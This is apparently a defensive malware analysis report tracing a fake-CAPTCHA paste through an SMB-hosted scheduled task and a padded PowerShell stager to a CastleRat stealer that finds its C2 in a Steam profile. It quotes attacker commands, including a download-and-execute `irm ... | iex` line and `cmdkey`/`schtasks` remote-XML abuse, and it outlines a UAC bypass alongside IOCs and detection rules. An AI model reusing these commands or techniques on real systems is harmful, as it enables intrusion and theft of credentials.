---
id: castle-rat-delivery-chain
title: "CastleRat Reads Its C2 from a Steam Profile"
summary: "A fake CAPTCHA paste pulls a scheduled task over SMB and ends in a CastleRat implant that finds its C2 in a Steam profile name."
category: DFIR
date: 2026-10-02
tags: [clickfix, rat, castle-rat, delivery-chain, windows, malware]
---

# CastleRat Reads Its C2 from a Steam Profile

*Sanitized: no client-identifying details. IOCs shared for defensive use.*

## TL;DR

- A fake Cloudflare CAPTCHA paste stores guest SMB credentials and creates a scheduled task (`Lowks`) from an XML file on an attacker share.
- The task runs a junk-padded PowerShell stager that drops a .NET loader (`maestrovsd.exe`), which pulls signed Python runtimes and PyArmor-protected `.pyc` payloads.
- Execution elevates via `ComputerDefaults.exe` UAC bypass and launches CastleRat, which reads its C2 address from a Steam profile name.
- The Steam profile rotated between detonation and later inspection, allowing the operator to redirect implants without rebuilding the binary.

```
CLASS   : ClickFix loader -> RAT / infostealer
VECTOR  : Fake CAPTCHA paste -> SMB scheduled task XML
IMPLANT : CastleRat / NightShadeC2 (bundled Python + .NET loader)
C2      : 45.88.106[.]190:4545 (Steam dead-drop) / 8.3.0[.]253 (backup)
IMPACT  : Browser, crypto wallet, password manager, VPN, FTP theft + screenshots
```

## Attack Chain

<!-- chain -->

```
CAPTCHA paste → cmd.exe
  → cmdkey + schtasks /XML from \\195.10.205[.]171\kxc\full.xml
  → task "Lowks": irm yhofgafjle[.]com | iex
  → junk-padded stager → maestrovsd.exe (.NET loader)
  → bundled Python in C:\ProgramData\<random>\ running install.pyc / melody.pyc
  → ComputerDefaults.exe UAC bypass
  → Steam profile → C2 → CastleRat
```

## Analysis

### 1. CAPTCHA paste to SMB scheduled task

Endpoint telemetry preserved the pasted one-liner in full: `cmdkey` stored guest credentials for `195.10.205[.]171` and `schtasks /create /xml` imported `Lowks` directly from `\\195.10.205[.]171\kxc\full.xml`. A trailing `REM I am not a robot - Cloudflare ID: …` disguised the paste as CAPTCHA verification. Hosting the task XML on SMB lets the operator swap downstream commands without modifying the lure.

### 2. Padded PowerShell stager, bundled Python, and UAC bypass

The scheduled task runs `irm yhofgafjle[.]com | iex`. Inspecting the served script showed hundreds of lines of dead variables and no-op functions (randomized per deployment to dilute AMSI) surrounding a single download-and-run function that drops `maestrovsd.exe`, a ~150 KB .NET loader.

`maestrovsd.exe` fetches full signed Python 3.9 and 3.13 runtimes along with `install.pyc` and `melody.pyc` from `162.33.177[.]16` and `adamcold[.]com`. Execution traces show signed `pythonw.exe` running from two random `C:\ProgramData\` folders so attacker bytecode executes inside a trusted binary. `pythonw.exe` then spawned `ComputerDefaults.exe` at High integrity—consistent with an `ms-settings` registry hijack.

### 3. Steam dead drop and stealer payload

The implant fetches a Steam Community profile and reads its C2 directly from the profile name in plain text:

![Steam profile dead-drop resolver](assets/steam-dead-drop.png)

```
Detonation C2 : 45.88.106[.]190:4545  (backup: 8.3.0[.]253)
Later capture : nicushka[.]com        (Steam profile name updated in place)
```

Config extraction also recovered an RC4 key (`Ymbjo9tV4hdp2Lt0`) that decrypts two additional in-memory stages (~5 MB and ~15 MB). Sandbox verdicts and YARA hits on process dumps tag both CastleRat and NightShadeC2. Once active, the implant operates as a full stealer targeting Chrome, Edge, and Firefox data, crypto wallets and extensions, 1Password and NordPass directories, VPN configs, FTP clients, and screenshots.

## Open Questions

- **Lure page & registry write:** The lure webpage was not preserved, and the `ms-settings` registry modification was inferred from the High-integrity `ComputerDefaults.exe` spawn rather than observed directly.
- **PyArmor `.pyc` internals & family overlap:** Both `.pyc` files are PyArmor-protected, blocking static analysis; the CastleRat / NightShadeC2 attribution rests on sandbox verdicts, YARA hits, and infrastructure overlap rather than a code comparison.

## Detection

- **SMB-backed scheduled task paste:** `cmdkey /add:<ip>` combined with `schtasks /create /xml` pointing at a UNC path in one command line.
- **Bundled Python in `ProgramData`:** Signed `pythonw.exe` executing `.pyc` files out of random directories under `C:\ProgramData\`.
- **`ComputerDefaults.exe` UAC bypass:** `pythonw.exe` spawning `ComputerDefaults.exe` at High integrity, or any write to `...\Classes\ms-settings\Shell\Open\command` followed by `ComputerDefaults.exe`.

## ATT&CK

| ID | Technique | Where |
|----|-----------|-------|
| T1204.004 | User Execution: Malicious Copy and Paste | CAPTCHA paste |
| T1053.005 | Scheduled Task/Job: Scheduled Task | `Lowks` task from the SMB XML |
| T1059.001 | Command and Scripting Interpreter: PowerShell | Stager |
| T1027 | Obfuscated Files or Information | Junk-padded stager, PyArmor |
| T1548.002 | Abuse Elevation Control Mechanism: Bypass User Account Control | `ComputerDefaults.exe` |
| T1555.003 | Credentials from Password Stores: Credentials from Web Browsers | Stealer |
| T1113 | Screen Capture | Stealer |
| T1102.001 | Web Service: Dead Drop Resolver | Steam profile |
| T1573.001 | Encrypted Channel: Symmetric Cryptography | RC4-decrypted stages |

## IOCs

### Network

```
195.10.205[.]171                             SMB staging (cmdkey target)
yhofgafjle[.]com                             PowerShell stager
162.33.177[.]16                              Payload host
adamcold[.]com                               Payload host
212.43.154[.]198:23814                       First C2 in the sandbox run of maestrovsd.exe
45.88.106[.]190:4545                         Resolved C2
8.3.0[.]253                                  Backup C2
steamcommunity[.]com/id/dpmorin49sdiw302fw   Dead drop
nicushka[.]com                               Profile name at the time of the screenshot
```

### Hashes

```
maestrovsd.exe  e25534efbab99f08ca802c6d3974c2ff7c47ddd6e6ed71a84a94c2fddd7de4e2
install.pyc     b953bb0acb76848f889909256d67d01d44cc45d83c8bfc3421783ac0a79688fc
melody.pyc      91919832f20d8fb78bab82844a430ecbe02a07df3f317316a8c34f54e3bb45c2
```

### Host

```
Scheduled task "Lowks" (XML from \\195.10.205[.]171\kxc\full.xml)
C:\ProgramData\5171NWNrWQ\
C:\ProgramData\92WKzFYLqB\
C:\Windows\Temp\TrHtWFGyRY.exe
%LOCALAPPDATA%\NiceNickAlliceRachelCoach*
%LOCALAPPDATA%\StreamEtheriumLife*
RC4 key: Ymbjo9tV4hdp2Lt0
```
